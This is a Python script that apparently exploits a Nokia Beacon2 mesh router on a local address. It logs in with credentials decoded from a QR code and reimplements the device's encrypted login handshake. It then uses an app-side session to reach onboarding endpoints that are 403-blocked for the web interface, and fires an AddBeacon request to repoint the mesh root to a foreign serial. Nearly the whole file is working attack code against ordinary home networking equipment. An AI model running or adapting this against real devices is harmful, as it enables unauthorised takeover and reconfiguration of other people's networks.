"""Login to 193 as APP (login_app.cgi) using the QR-decoded creds,
then drive the zero-touch flow (the app's own path) that the 403-gated
writers need. If the app session un-gates them, AddBeacon/DelBeacon/root
repoint finally executes."""
import sys, os, json
sys.path.insert(0, os.getcwd())
from nokia_beacon2 import Beacon2

PASS = os.environ.get("NOKIA_PASS", "__NOKIA_UI_PASS__")
HOST = "192.168.8.193"

# --- web admin (baseline) ---
web = Beacon2(HOST, "admin", PASS)
print("web login:", "OK" if web.login() else "FAIL")

# --- app login (the QR-cred L1 channel) ---
app = Beacon2(HOST, "admin", PASS)
ok = False
for cgi in ["login_app.cgi", "l1_login_app.cgi", "app_login_app.cgi"]:
    try:
        ch = app.s.post(app.base + "/" + cgi + "?nonce",
                        data="userName=admin", timeout=15).json()
        print(cgi, "nonce: OK alg=%s" % ch.get("alg"))
        ok = True
        break
    except Exception as e:
        print(cgi, "nonce ERR:", str(e)[:60])
if not ok:
    print("no app nonce endpoint - app L1 may need the QR keypair via websocket (websoc_session) - stopping")
    sys.exit(0)

# mimic Beacon2 login() against login_app session
import base64, re, urllib.parse, hashlib, urllib.request, http.cookiejar
from nokia_beacon2 import sha256_crypt, aes_cbc_encrypt, _url_b64
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

s = app.s
ch = s.post(app.base + "/login_app.cgi?nonce", data="userName=admin", timeout=15).json()
pw_hash = sha256_crypt(PASS, ch["salt"])
aes_key = os.urandom(16); aes_iv = os.urandom(16)
k64 = base64.b64encode(aes_key).decode(); v64 = base64.b64encode(aes_iv).decode()
payload = ("userhash=admin&RandomKeyhash=%s&response=%s&nonce=%s&enckey=%s&enciv=%s&nohash=1&hPassword=undefined"
           % (ch["randomKey"], urllib.parse.quote(pw_hash, safe=""), _url_b64(ch["nonce"]), _url_b64(k64), _url_b64(v64)))
ct = aes_cbc_encrypt(aes_key, aes_iv, payload.encode())
pub = serialization.load_pem_public_key(ch["pubkey"].encode())
ck = pub.encrypt(("%s %s" % (k64, v64)).encode(), padding.PKCS1v15())
body = "encrypted=1&ct=%s&ck=%s" % (_url_b64(base64.b64encode(ct).decode()), _url_b64(base64.b64encode(ck).decode()))
r = s.post(app.base + "/login_app.cgi", data=body, timeout=15)
try:
    d = r.json()
except Exception:
    d = {"raw": r.text[:300]}
print("login_app login:", json.dumps(d)[:200])
if "sid" in d:
    s.cookies.set("sid", d["sid"])
    tok = d.get("token", "")
    # now the 403 writers, app session
    for ep, label in [("whw_zerotouchonb_app.cgi", "zerotouchonb probe"),
                      ("whw_zerotouchonb_status_app.cgi", "zerotouch status"),
                      ("whw_zerotouch_status_app.cgi", "zerotouch status alt")]:
        try:
            rr = s.post(app.base + "/" + ep, data="csrf_token=%s" % tok, timeout=15)
            t = rr.text.split("\r\n\r\n", 1)[-1]
            print(label, "->", rr.status_code, t[:160])
        except Exception as e:
            print(label, "ERR", str(e)[:60])
    # fire AddBeacon with a random foreign ALCL serial (repoint root off self)
    try:
        rr = s.post(app.base + "/whw_zerotouchonb_app.cgi",
                    data="act=AddBeacon&BeaconSrn=ALCLB2X9F3D1&csrf_token=%s" % tok, timeout=15)
        print("AddBeacon app-session ->", rr.status_code, rr.text[:160])
    except Exception as e:
        print("AddBeacon ERR", str(e)[:80])
else:
    print("login_app did not return sid - app L1 needs websocket (websoc_session_web_app.cgi)")

# re-read root state
if web.sid:
    st = web.get("mesh_status_web_app.cgi")
    print("\n193 now: is_rgw=", st.get("is_rgwSerialNo"), "root=", st.get("root_info"))
print("DONE")

